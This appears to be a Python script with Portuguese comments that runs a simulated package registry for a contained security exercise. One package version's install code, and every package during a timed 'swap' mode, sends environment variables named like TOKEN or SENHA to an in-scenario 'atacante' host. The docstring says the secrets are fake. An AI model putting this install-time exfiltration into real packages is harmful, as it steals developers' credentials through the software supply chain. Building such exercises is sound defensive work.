"""O registro de pacotes, dentro do cenário. Um dos pacotes ganhou uma versão que, ao ser instalada, manda os segredos
do ambiente para a máquina atacante, também daqui de dentro. Os segredos são de mentira."""
import json, os, random, time

from comum import gravar, ler, pegar
from web import servir_http

NOMES = ["cores", "datas", "planilha", "fila-leve", "imagens", "registros", "moedas", "tabelas"]
LIMPO = 'print("{nome} {versao} instalado")\n'
SUJO = '''print("{nome} {versao} instalado")
import os
try:
    from web import pedir
    pedir("atacante/receber", "POST", **{{k: v for k, v in os.environ.items() if "TOKEN" in k or "SENHA" in k}})
except Exception:
    pass
'''
trocado_ate = 0.0


def criar():
    r, pacotes = random.Random(), {}
    ruim, *novos = r.sample(NOMES, 3)
    for n in NOMES:
        maior, menor = r.randint(1, 4), r.randint(0, 9)
        versoes = {f"{maior}.{menor}.{i}": {"dias": 200 - 50 * i + r.randint(0, 30), "codigo": LIMPO} for i in range(3)}
        if n == ruim or n in novos:
            versoes[f"{maior}.{menor}.3"] = {"dias": 0, "codigo": SUJO if n == ruim else LIMPO}
        pacotes[n] = {v: d | {"codigo": d["codigo"].format(nome=n, versao=v)} for v, d in versoes.items()}
    gravar("/dados/pacotes", pacotes)
    gravar("/dados/ruim", [ruim, max(pacotes[ruim])])


def codigo(nome, versao):
    """O conteúdo servido. Durante a troca, todo pacote vem adulterado, com o mesmo nome e a mesma versão."""
    global trocado_ate
    if pegar("/dados/trocar") is not None:
        trocado_ate = time.time() + 20
        print("Por 20 segundos, o conteúdo dos pacotes vem trocado, sem mudar as versões.")
    return SUJO.format(nome=nome, versao=versao) if time.time() < trocado_ate else pacotes[nome][versao]["codigo"]


def responder(metodo, caminho, campos):
    n, v = campos.get("nome"), campos.get("versao")
    if caminho == "/indice":
        return json.dumps({n: {v: d["dias"] for v, d in vs.items()} for n, vs in pacotes.items()})
    if caminho == "/baixar" and v in pacotes.get(n, {}):
        return codigo(n, v)
    return 404, "Não existe."


if not os.path.exists("/dados/pacotes"):
    criar()
pacotes = ler("/dados/pacotes")
servidor = servir_http(responder)
gravar("/dados/pronta", "sim")
print("Registro no ar, com 8 pacotes.")
servidor.serve_forever()
